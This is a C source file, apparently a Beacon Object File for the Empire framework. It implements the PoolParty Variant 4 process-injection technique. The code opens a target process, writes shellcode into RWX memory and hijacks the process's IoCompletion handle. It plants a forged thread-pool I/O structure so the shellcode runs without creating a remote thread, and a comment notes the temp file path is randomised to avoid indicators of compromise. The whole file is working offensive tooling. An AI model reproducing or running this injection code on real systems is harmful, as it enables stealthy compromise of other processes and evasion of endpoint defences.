/*
 * poolparty_v4.c — PoolParty Variant 4: TP_IO completion callback injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Creates a temporary overlapped file and a TP_IO backed by the
 * shellcode address, patches the PendingIrpCount and Callback fields, writes
 * the FULL_TP_IO into the target, re-associates the file with the target's
 * IoCompletion port via ZwSetInformationFile, then triggers execution by
 * issuing an overlapped write — no CreateRemoteThread / NtCreateThreadEx needed.
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateFileW(LPCWSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES,
                                                     DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteFile(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetTempPathW(DWORD, LPWSTR);
DECLSPEC_IMPORT UINT    WINAPI KERNEL32$GetTempFileNameW(LPCWSTR, LPCWSTR, UINT, LPWSTR);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DeleteFileW(LPCWSTR);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwSetIoCompletion(HANDLE, PVOID, PVOID, NTSTATUS, ULONG_PTR);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$ZwSetInformationFile(HANDLE, PVOID, PVOID, ULONG, ULONG);

/* Threadpool API (KERNEL32) */
DECLSPEC_IMPORT PTP_IO WINAPI KERNEL32$CreateThreadpoolIo(HANDLE, PTP_WIN32_IO_CALLBACK, PVOID, PTP_CALLBACK_ENVIRON);
DECLSPEC_IMPORT void   WINAPI KERNEL32$CloseThreadpoolIo(PTP_IO);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef IO_COMPLETION_ALL_ACCESS
#define IO_COMPLETION_ALL_ACCESS (0x001F0003)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif
/* FileReplaceCompletionInformation = 61 */
#ifndef FileReplaceCompletionInformation
#define FileReplaceCompletionInformation 61
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/* FILE_COMPLETION_INFORMATION for ZwSetInformationFile */
typedef struct _FILE_COMPLETION_INFORMATION {
    HANDLE  Port;
    PVOID   Key;
} FILE_COMPLETION_INFORMATION;

/* IO_STATUS_BLOCK */
typedef struct _IO_STATUS_BLOCK_BOF {
    union { NTSTATUS Status; PVOID Pointer; };
    ULONG_PTR Information;
} IO_STATUS_BLOCK_BOF;

/* Minimal thread-pool structs needed for TP_IO injection */
typedef struct _TPP_REFCOUNT        { volatile INT32 Refcount; } TPP_REFCOUNT;
typedef struct _TPP_PH_LINKS        { LIST_ENTRY Siblings; LIST_ENTRY Children; INT64 Key; } TPP_PH_LINKS;
typedef struct _TPP_ITE_WAITER      { struct _TPP_ITE_WAITER* Next; void* ThreadId; } TPP_ITE_WAITER;
typedef struct _TPP_ITE             { TPP_ITE_WAITER* First; } TPP_ITE;
typedef struct _TPP_FLAGS_COUNT     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT;
typedef struct _TPP_BARRIER         { volatile TPP_FLAGS_COUNT Ptr; RTL_SRWLOCK WaitLock; TPP_ITE WaitList; } TPP_BARRIER;
typedef struct _TPP_CALLER          { void* ReturnAddress; } TPP_CALLER;
typedef struct _TP_CLEANUP_GROUP    {
    TPP_REFCOUNT Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP;

typedef struct _TPP_CLEANUP_GROUP_MEMBER {
    TPP_REFCOUNT     Refcount;
    long             Padding_233;
    const void*      VFuncs;
    TP_CLEANUP_GROUP* CleanupGroup;
    void*            CleanupGroupCancelCallback;
    void*            FinalizationCallback;
    LIST_ENTRY       CleanupGroupMemberLinks;
    TPP_BARRIER      CallbackBarrier;
    void*            Callback;
    void*            Context;
    void*            ActivationContext;
    void*            SubProcessTag;
    GUID             ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*            RaceDll;
    void*            Pool;
    LIST_ENTRY       PoolObjectLinks;
    volatile INT32   Flags;
    long             Padding_234;
    TPP_CALLER       AllocCaller;
    TPP_CALLER       ReleaseCaller;
    INT32            CallbackPriority;
    INT32            __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER;

typedef struct _TP_TASK_CALLBACKS_V4 { void* ExecuteCallback; void* Unposted; } TP_TASK_CALLBACKS_V4;
typedef struct _TP_TASK_V4           {
    TP_TASK_CALLBACKS_V4* Callbacks; UINT32 NumaNode; UINT8 IdealProcessor; char Padding[3]; LIST_ENTRY ListEntry;
} TP_TASK_V4;

typedef struct _TP_DIRECT_BOF4 {
    TP_TASK_V4  Task;
    UINT64      Lock;
    LIST_ENTRY  IoCompletionInformationList;
    void*       Callback;
    UINT32      NumaNode;
    UINT8       IdealProcessor;
    char        Padding[3];
} TP_DIRECT_BOF4;

typedef struct _FULL_TP_IO {
    TPP_CLEANUP_GROUP_MEMBER CleanupGroupMember;
    TP_DIRECT_BOF4           Direct;
    void*                    File;
    volatile INT32           PendingIrpCount;
    INT32                    __PADDING__[1];
} FULL_TP_IO, *PFULL_TP_IO;

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName(HANDLE hProcess, const wchar_t* targetType,
                                     int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaTPIO: implements PoolParty Variant 4.
 *
 * Adapted from RemoteTpIoInsertion::SetupExecution().
 *
 * Creates a local overlapped file and a TP_IO backed by the shellcode address,
 * patches CleanupGroupMember.Callback and PendingIrpCount, writes the FULL_TP_IO
 * into the target, associates the file with the target's IoCompletion port via
 * ZwSetInformationFile(FileReplaceCompletionInformation), then triggers with
 * an overlapped WriteFile.
 */
static BOOL InjectViaTPIO(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    (void)shellcodeLen;

    /* Step 1: Hijack the target's IoCompletion handle */
    wchar_t ioType[13] = { L'I',L'o',L'C',L'o',L'm',L'p',L'l',L'e',
                           L't',L'i',L'o',L'n',L'\0' };
    HANDLE hIoCompletion = HijackHandleByTypeName(hProcess, ioType, 12, IO_COMPLETION_ALL_ACCESS);
    if (!hIoCompletion) return FALSE;

    /* Step 2: Create a local temporary overlapped file (randomised path — no static IoC) */
    wchar_t tempDir[MAX_PATH];
    wchar_t tempPath[MAX_PATH];

    if (!KERNEL32$GetTempPathW(MAX_PATH, tempDir)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] GetTempPathW failed: %lu\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* GetTempFileNameW creates the file and returns the unique path */
    if (!KERNEL32$GetTempFileNameW(tempDir, L"pp4", 0, tempPath)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] GetTempFileNameW failed: %lu\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    /* Re-open with FILE_FLAG_OVERLAPPED (GetTempFileNameW opens without it) */
    HANDLE hFile = KERNEL32$CreateFileW(
        tempPath,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL | FILE_FLAG_OVERLAPPED,
        NULL);

    if (hFile == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateFileW failed: %lu\n", KERNEL32$GetLastError());
        KERNEL32$DeleteFileW(tempPath);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created temporary overlapped file for TP_IO trigger\n");

    /* Step 3: Create local TP_IO with shellcode as callback */
    PTP_IO pTpIo = KERNEL32$CreateThreadpoolIo(
        hFile, (PTP_WIN32_IO_CALLBACK)pShellcode, NULL, NULL);
    if (!pTpIo) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateThreadpoolIo failed: %lu\n", KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hFile);
        KERNEL32$DeleteFileW(tempPath);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created TP_IO structure associated with the shellcode\n");

    PFULL_TP_IO pLocalIo = (PFULL_TP_IO)(void*)pTpIo;

    /* Patch: ensure CleanupGroupMember.Callback is set to shellcode */
    pLocalIo->CleanupGroupMember.Callback = pShellcode;

    /* Patch: increment PendingIrpCount (upstream comment: "Start async IO operation") */
    pLocalIo->PendingIrpCount++;

    /* Step 4: Allocate remote FULL_TP_IO */
    PFULL_TP_IO pRemoteIo = (PFULL_TP_IO)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_IO),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!pRemoteIo) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_IO) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseThreadpoolIo(pTpIo);
        KERNEL32$CloseHandle(hFile);
        KERNEL32$DeleteFileW(tempPath);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_IO in target at %p\n", pRemoteIo);

    /* Step 5: Write FULL_TP_IO to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteIo, pLocalIo, sizeof(FULL_TP_IO), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_IO) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteIo, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolIo(pTpIo);
        KERNEL32$CloseHandle(hFile);
        KERNEL32$DeleteFileW(tempPath);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_IO structure to target process\n");

    /* Step 6: Re-associate the file with the target's IoCompletion port.
     *
     * FileReplaceCompletionInformation (61) replaces the completion port
     * without requiring a SYNCHRONIZE wait.
     *
     * FileIoCompletionInformation.Key = &pRemoteIo->Direct
     * (the TP_DIRECT struct embedded in the FULL_TP_IO, in target memory)
     */
    IO_STATUS_BLOCK_BOF iosb;
    for (int i = 0; i < (int)sizeof(iosb); i++) ((char*)&iosb)[i] = 0;

    FILE_COMPLETION_INFORMATION fci;
    fci.Port = hIoCompletion;
    fci.Key  = &pRemoteIo->Direct;

    NTSTATUS status = NTDLL$ZwSetInformationFile(
        hFile,
        &iosb,
        &fci,
        sizeof(fci),
        (ULONG)FileReplaceCompletionInformation);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] ZwSetInformationFile(FileReplaceCompletionInformation) failed: 0x%08lx\n",
            (unsigned long)status);
        KERNEL32$VirtualFreeEx(hProcess, pRemoteIo, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolIo(pTpIo);
        KERNEL32$CloseHandle(hFile);
        KERNEL32$DeleteFileW(tempPath);
        KERNEL32$CloseHandle(hIoCompletion);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Re-associated file with target IoCompletion port (Key=%p)\n",
        fci.Key);

    /* Step 7: Issue an overlapped write to trigger the IoCompletion packet.
     *
     * The write will complete immediately (or error is fine — we just need
     * the I/O completion packet to be queued).
     */
    static const char poem[] = "PoolParty";
    OVERLAPPED ov;
    for (int i = 0; i < (int)sizeof(ov); i++) ((char*)&ov)[i] = 0;

    KERNEL32$WriteFile(hFile, poem, (DWORD)(sizeof(poem) - 1), NULL, &ov);

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Issued overlapped write to trigger IoCompletion packet\n");

    KERNEL32$CloseThreadpoolIo(pTpIo);
    KERNEL32$CloseHandle(hFile);
    KERNEL32$DeleteFileW(tempPath);
    KERNEL32$CloseHandle(hIoCompletion);

    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 4: trigger execution via TP_IO completion callback overwrite */
    if (!InjectViaTPIO(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] TP_IO injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v4 (TP_IO): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
